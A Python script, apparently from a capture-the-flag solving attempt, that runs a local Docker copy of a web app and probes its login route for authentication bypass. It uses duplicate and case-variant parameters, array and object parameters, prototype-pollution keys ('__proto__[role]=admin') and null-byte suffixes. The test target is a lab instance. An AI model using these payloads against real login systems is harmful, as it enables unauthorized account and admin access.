#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
from urllib.parse import quote, urlencode
import hashlib
import http.client
import json
import os
import shutil
import socket
import sqlite3
import subprocess
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "login_body_shape_probe"
RUNTIME = OUT / "runtime"
IMAGE = "whcms-codex03-init:latest"
NAME = "whcms-codex08-login-shapes"
PORT = 18134


def run(cmd, **kwargs):
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kwargs)


def chmod_tree(root: Path) -> None:
    for p in root.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def copy_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    # Positive control only. Bypass cases are judged by wrong/missing-password success.
    conn = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    conn.execute("update users set password_hash=? where username='reader'", (hashlib.sha256(b"readerpw").hexdigest(),))
    conn.commit()
    conn.close()
    chmod_tree(OUT)


def start_stack():
    run(["docker", "rm", "-f", NAME])
    script = """
set -euo pipefail
export UPLOAD_DIR=/app/uploads
export PUBLIC_KEY_PATH=/app/config/uov_public.bin
export PRIVATE_KEY_PATH=/run/whcms/uov_private.json
export SIGNER_SECRET_PATH=/run/whcms/signer_secret
gosu whcms /app/bin/whcms-signer > /work/solve/attempt-codex-08/login_body_shape_probe/signer.stdout 2> /work/solve/attempt-codex-08/login_body_shape_probe/signer.stderr &
gosu whcms /app/bin/whcms-web > /work/solve/attempt-codex-08/login_body_shape_probe/web.stdout 2> /work/solve/attempt-codex-08/login_body_shape_probe/web.stderr &
sleep 300
""".strip()
    cmd = [
        "docker",
        "run",
        "--name",
        NAME,
        "--rm",
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{PORT}:3000",
        "-v",
        f"{CHAL}:/work",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        script,
    ]
    proc = subprocess.Popen(
        cmd,
        stdout=(OUT / "docker.stdout").open("wb"),
        stderr=(OUT / "docker.stderr").open("wb"),
    )
    for _ in range(120):
        try:
            with socket.create_connection(("127.0.0.1", PORT), timeout=0.3) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        if proc.poll() is not None:
            break
        time.sleep(0.25)
    raise RuntimeError("web stack did not become ready")


def request(method: str, path: str, body: bytes = b"", headers: dict[str, str] | None = None):
    conn = http.client.HTTPConnection("127.0.0.1", PORT, timeout=3)
    conn.request(method, path, body=body, headers=headers or {})
    resp = conn.getresponse()
    data = resp.read()
    out = {
        "status": resp.status,
        "reason": resp.reason,
        "headers": {k.lower(): v for k, v in resp.getheaders()},
        "body_prefix": data[:1000].decode("utf-8", "replace"),
    }
    conn.close()
    return out


def login_case(label: str, query: str):
    resp = request("GET", "/login?" + query, b"", {})
    cookie = resp["headers"].get("set-cookie", "")
    dash = {}
    if cookie:
        dash = request("GET", "/dashboard", b"", {"Cookie": cookie.split(";", 1)[0]})
    dashboard = dash.get("body_prefix", "")
    return {
        "label": label,
        "query": query,
        "status": resp["status"],
        "location": resp["headers"].get("location", ""),
        "set_cookie": cookie,
        "dashboard_status": dash.get("status"),
        "dashboard_has_reader": "reader" in dashboard,
        "dashboard_has_whale": "whale" in dashboard,
        "dashboard_has_admin": "admin" in dashboard.lower(),
        "body_prefix": resp["body_prefix"][:300],
        "dashboard_prefix": dashboard[:500],
    }


def form(fields: list[tuple[str, str]]) -> str:
    return urlencode(fields)


def main() -> None:
    copy_runtime()
    proc = None
    cases = [
        ("control_reader_good", form([("username", "reader"), ("password", "readerpw")])),
        ("reader_wrong_password", form([("username", "reader"), ("password", "wrong")])),
        ("reader_missing_password", form([("username", "reader")])),
        ("whale_empty_password", form([("username", "whale"), ("password", "")])),
        ("whale_wrong_with_role_admin", form([("username", "whale"), ("password", "wrong"), ("role", "admin")])),
        ("reader_good_with_role_admin", form([("username", "reader"), ("password", "readerpw"), ("role", "admin")])),
        ("duplicate_username_reader_then_whale", "username=reader&username=whale&password=readerpw"),
        ("duplicate_username_whale_then_reader", "username=whale&username=reader&password=readerpw"),
        ("duplicate_password_wrong_then_good", "username=reader&password=wrong&password=readerpw"),
        ("duplicate_password_good_then_wrong", "username=reader&password=readerpw&password=wrong"),
        ("array_username", "username[]=reader&password=readerpw"),
        ("object_username", "username[name]=reader&password=readerpw"),
        ("object_password", "username=reader&password[value]=readerpw"),
        ("proto_role_login", "username=reader&password=readerpw&__proto__[role]=admin&__proto__[username]=whale"),
        ("constructor_role_login", "username=reader&password=readerpw&constructor[prototype][role]=admin&constructor[prototype][username]=whale"),
        ("encoded_null_username_suffix", "username=reader%00whale&password=readerpw"),
        ("encoded_null_password_suffix", "username=reader&password=readerpw%00wrong"),
        ("semicolon_separator", "username=reader;password=readerpw"),
        ("json_string_username", "username=" + quote(json.dumps(["reader", "whale"])) + "&password=readerpw"),
        ("json_string_password", "username=reader&password=" + quote(json.dumps(["wrong", "readerpw"]))),
        ("case_variant_params", "Username=reader&Password=readerpw&username=whale&password=wrong"),
    ]
    try:
        proc = start_stack()
        rows = [login_case(*case) for case in cases]
        interesting = [
            r["label"]
            for r in rows
            if r["label"] != "control_reader_good"
            and (r["set_cookie"] or r["dashboard_has_admin"] or r["dashboard_has_whale"] or r["status"] >= 500)
        ]
        summary = {
            "case_count": len(rows),
            "interesting": interesting,
            "session_cases": [r["label"] for r in rows if r["set_cookie"]],
            "admin_dashboard_cases": [r["label"] for r in rows if r["dashboard_has_admin"] or r["dashboard_has_whale"]],
            "server_error_cases": [r["label"] for r in rows if r["status"] >= 500],
        }
        (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
        (OUT / "rows.jsonl").write_text("\n".join(json.dumps(r) for r in rows) + "\n")
        print(json.dumps(summary, indent=2))
    finally:
        run(["docker", "rm", "-f", NAME])
        if proc and proc.poll() is None:
            proc.kill()


if __name__ == "__main__":
    main()
